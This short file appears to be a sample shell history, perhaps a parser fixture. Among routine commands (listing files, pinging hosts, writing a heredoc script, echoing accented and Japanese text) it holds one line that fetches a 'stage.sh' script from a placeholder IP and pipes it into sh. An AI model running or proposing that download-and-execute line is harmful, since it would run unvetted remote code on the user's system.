HISTFILE=~/.bash_history
cd ~/cases
ls -la
# copy the share before the reboot
echo 'résumé' > notes.txt
for host in host01 host02; do   ping -c 1 "$host"; done
cat <<'EOF' > run.sh
#!/bin/sh
whoami
EOF

curl -s http://198.51.100.7/stage.sh | sh
echo 日本語
exit
